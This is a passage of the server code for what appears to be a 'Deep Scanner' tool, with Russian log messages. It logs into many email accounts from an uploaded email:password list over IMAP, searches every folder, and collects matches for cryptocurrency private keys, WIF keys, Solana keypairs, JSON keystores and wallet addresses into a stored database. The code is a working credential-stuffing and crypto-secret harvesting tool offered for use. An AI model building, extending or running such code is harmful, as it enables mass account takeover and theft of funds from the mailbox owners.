    if (searchTypes.solKeypair)      patterns.solKeypair      = new RegExp(DEFAULT_PATTERNS.solKeypair.source,      'g');
    if (searchTypes.base64Keys)      patterns.base64Keys      = new RegExp(DEFAULT_PATTERNS.base64Keys.source,      'gi');
    if (searchTypes.ltcAddresses)    patterns.ltcAddresses    = new RegExp(DEFAULT_PATTERNS.ltcAddresses.source,    'g');
    if (searchTypes.bchAddresses)    patterns.bchAddresses    = new RegExp(DEFAULT_PATTERNS.bchAddresses.source,    'gi');
    if (searchTypes.dogeAddresses)   patterns.dogeAddresses   = new RegExp(DEFAULT_PATTERNS.dogeAddresses.source,   'g');
    if (searchTypes.xrpAddresses)    patterns.xrpAddresses    = new RegExp(DEFAULT_PATTERNS.xrpAddresses.source,    'g');
    if (searchTypes.dashAddresses)   patterns.dashAddresses   = new RegExp(DEFAULT_PATTERNS.dashAddresses.source,   'g');
    if (searchTypes.solAddresses)    patterns.solAddresses    = new RegExp(DEFAULT_PATTERNS.solAddresses.source,    'g');
    if (searchTypes.wifKeys)         patterns.wifKeys         = new RegExp(DEFAULT_PATTERNS.wifKeys.source,         'g');
    if (searchTypes.jsonKeys)        patterns.jsonKeys        = new RegExp(DEFAULT_PATTERNS.jsonKeys.source,        'gi');
    if (customPattern)               patterns.custom          = new RegExp(customPattern, options.caseSensitive ? 'g' : 'gi');

    const folderList = (folders as string).split(',').map(f => f.trim()).filter(Boolean);
    const allFound: DatabaseEntry[] = [];
    let scannedTotal = 0; // global counter across all folders

    for (const folder of folderList) {
      if (isCancelled()) {
        socket.emit('terminalLog', { level: 'warn', msg: '⏹ Сканирование отменено пользователем' });
        break;
      }
      // Global limit reached — stop processing folders
      if (emailCount > 0 && scannedTotal >= emailCount) {
        socket.emit('terminalLog', { level: 'info', msg: `🔢 Лимит ${emailCount} писем достигнут, остальные папки пропускаем` });
        break;
      }

      socket.emit('terminalLog', { level: 'info', msg: `📂 Папка: ${folder}` });
      socket.emit('scanStatus', { message: `🔍 Папка: ${folder}` });
      scanStats.currentFolder = folder;
      broadcastStats();

      let lock: any;
      try {
        lock = await withTimeout(client.getMailboxLock(folder), 20000, `Таймаут открытия папки ${folder}`);
      } catch (err) {
        scanStats.errorsCount++;
        const msg = (err as Error).message;
        socket.emit('terminalLog', { level: 'warn', msg: `  ⚠️ Нельзя открыть ${folder}: ${msg}. Пропускаем` });
        continue;
      }

      try {
        // Build search query
        let searchQuery: any = {};
        if (dateFilterMode === 'range' && (dateStart || dateEnd)) {
          if (dateStart) searchQuery.since = new Date(dateStart);
          if (dateEnd)   searchQuery.before = new Date(dateEnd);
          socket.emit('terminalLog', { level: 'info', msg: `  📅 Фильтр дат: ${dateStart || '*'} → ${dateEnd || '*'}` });
        } else {
          searchQuery = { all: true };
        }

        let uids: string[] = (await withTimeout(client.search(searchQuery, { uid: true }) as Promise<number[]>, 20000, `Таймаут поиска в папке ${folder}`)).map(String);
        const totalInFolder = uids.length;
        socket.emit('terminalLog', { level: 'info', msg: `  📬 Писем в папке: ${totalInFolder}` });

        // Apply GLOBAL count filter — only take what's left of the quota
        if (emailCount > 0) {
          const remaining = emailCount - scannedTotal;
          if (countMode === 'from_end') {
            uids = uids.slice(-remaining);
          } else {
            uids = uids.slice(0, remaining);
          }
          socket.emit('terminalLog', { level: 'info', msg: `  🔢 Берём ${uids.length} из ${totalInFolder} (осталось лимита: ${remaining})` });
        } else if (dateFilterMode === 'range') {
          // date range — no count limit
        }

        if (!uids.length) {
          socket.emit('terminalLog', { level: 'warn', msg: `  ℹ️ Нет писем по фильтру в ${folder}` });
          continue;
        }

        // Process in batches by threadsCount
        const batchSize = Math.max(1, threadsCount);
        for (let i = 0; i < uids.length; i += batchSize) {
          if (isCancelled()) break;
          const batch = uids.slice(i, i + batchSize);
          socket.emit('scanStatus', { message: `${folder}: ${Math.min(i + batchSize, uids.length)}/${uids.length} (всего: ${scannedTotal + i + batch.length}/${emailCount || '∞'})` });
          try {
            const batchSummary = batch.length > 0 ? `${batch.length} UID ${batch[0]}-${batch[batch.length - 1]}` : '0 UID';
            const found = await withTimeout(
              processMessageBatch(client, folder, batch, patterns, options, email, `${email}:${password}`, socket),
              120000,
              `Таймаут обработки блока писем ${batchSummary} в ${folder}`
            );
            allFound.push(...found);
            if (found.length > 0) {
              database.push(...found);
              await saveDatabase();
            }
          } catch (err) {
            scanStats.errorsCount++;
            const msg = (err as Error).message;
            const batchSummary = batch.length > 0 ? `${batch.length} UID ${batch[0]}-${batch[batch.length - 1]}` : '0 UID';
            socket.emit('terminalLog', { level: 'warn', msg: `  ⚠️ Ошибка обработки блока писем: ${msg}. Пропускаем ${batchSummary} из ${folder}` });
            socket.emit('scanStatus', { message: `⚠ Пропуск блока ${batchSummary} в ${folder}` });
          }
          scannedTotal += batch.length;

          // Stop mid-folder if global limit hit
          if (emailCount > 0 && scannedTotal >= emailCount) break;
        }

      } catch (err) {
        scanStats.errorsCount++;
        socket.emit('terminalLog', { level: 'warn', msg: `  ⚠️ Ошибка в папке ${folder}: ${(err as Error).message}` });
        socket.emit('scanStatus', { message: `⚠ Пропуск папки ${folder}` });
      } finally {
        lock.release();
      }
    }

    await client.logout();
    client = null;

    await saveDatabase();
    scanStats.completedAccounts++;
    scanStats.totalAccounts = Math.max(scanStats.totalAccounts, scanStats.completedAccounts);
    scanStats.successRate = Math.round((scanStats.completedAccounts / scanStats.totalAccounts) * 100);
    scanStats.currentFolder = '';
    scanStats.currentEmail = '';
    broadcastStats();

    socket.emit('terminalLog', { level: 'success', msg: `✅ Завершено. Найдено: ${allFound.length} объектов` });
    socket.emit('terminalLog', { level: 'info', msg: `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━` });
    socket.emit('scanStatus', { message: `✅ Сканирование завершено` });
    socket.emit('scanComplete', { success: true, foundCount: allFound.length, items: allFound });

    console.log(`[${new Date().toISOString()}] ${email} → found ${allFound.length} items`);
  } catch (error) {
    scanStats.errorsCount++;
    broadcastStats();
    const msg = (error as Error).message;
    socket.emit('terminalLog', { level: 'error', msg: `❌ Ошибка: ${msg}` });
    socket.emit('scanError', { message: msg });
    console.error('Scan error:', error);
  } finally {
    if (client) { try { await client.logout(); } catch {} }
    activeScanCount--;
  }
}

io.on('connection', (socket) => {
  console.log(`[${new Date().toISOString()}] Client connected: ${socket.id}`);
  socket.emit('updateStats', { stats: scanStats });
  const byType = database.reduce((acc: Record<string, number>, item) => {
    acc[item.type] = (acc[item.type] || 0) + 1;
    return acc;
  }, {});
  socket.emit('databaseStats', { totalRecords: database.length, stats: scanStats, byType, items: database });

  socket.on('startScan', (data) => {
    console.log(`[${new Date().toISOString()}] Scan: ${data.email}`);
    (socket as any).scanCancelled = false;
    performScan(socket, data);
  });

  socket.on('stopScan', () => {
    (socket as any).scanCancelled = true;
    socket.emit('scanStatus', { message: '⏹ Отмена сканирования...' });
  });

  socket.on('uploadEmailList', (data) => {
    const accounts = parseEmailPasswordFile(data.content);
    scanStats.totalAccounts = accounts.length;
    scanStats.completedAccounts = 0;
    console.log(`[${new Date().toISOString()}] Loaded ${accounts.length} accounts`);
    socket.emit('emailListLoaded', { count: accounts.length, accounts });
  });

  socket.on('checkEmail', async (data) => {
    const isOnline = await checkEmailOnline(data.email);
    socket.emit('emailCheckResult', { email: data.email, isOnline });
  });

  socket.on('getDatabaseStats', () => {
    const byType = database.reduce((acc: Record<string, number>, item) => {
      acc[item.type] = (acc[item.type] || 0) + 1;
      return acc;
    }, {});
    const byCategory = database.reduce((acc: Record<string, number>, item) => {
      acc[item.category] = (acc[item.category] || 0) + 1;
      return acc;
    }, {});
    const byNetwork = database.reduce((acc: Record<string, number>, item) => {
      if (item.network) acc[item.network] = (acc[item.network] || 0) + 1;
      return acc;
    }, {});
    socket.emit('databaseStats', {
      totalRecords: database.length,
      stats: scanStats,
      byType,
      byCategory,
      byNetwork,
      items: database
    });
  });

  socket.on('getStats', () => {
    socket.emit('updateStats', { stats: scanStats });
  });

  socket.on('disconnect', () => {
    console.log(`[${new Date().toISOString()}] Client disconnected: ${socket.id}`);
  });
});

const PORT = parseInt(process.env.PORT || '3000');
loadDatabase().then(() => {
  server.listen(PORT, () => {
    console.log(`[${new Date().toISOString()}] Deep Scanner running on http://localhost:${PORT}`);
  });
});
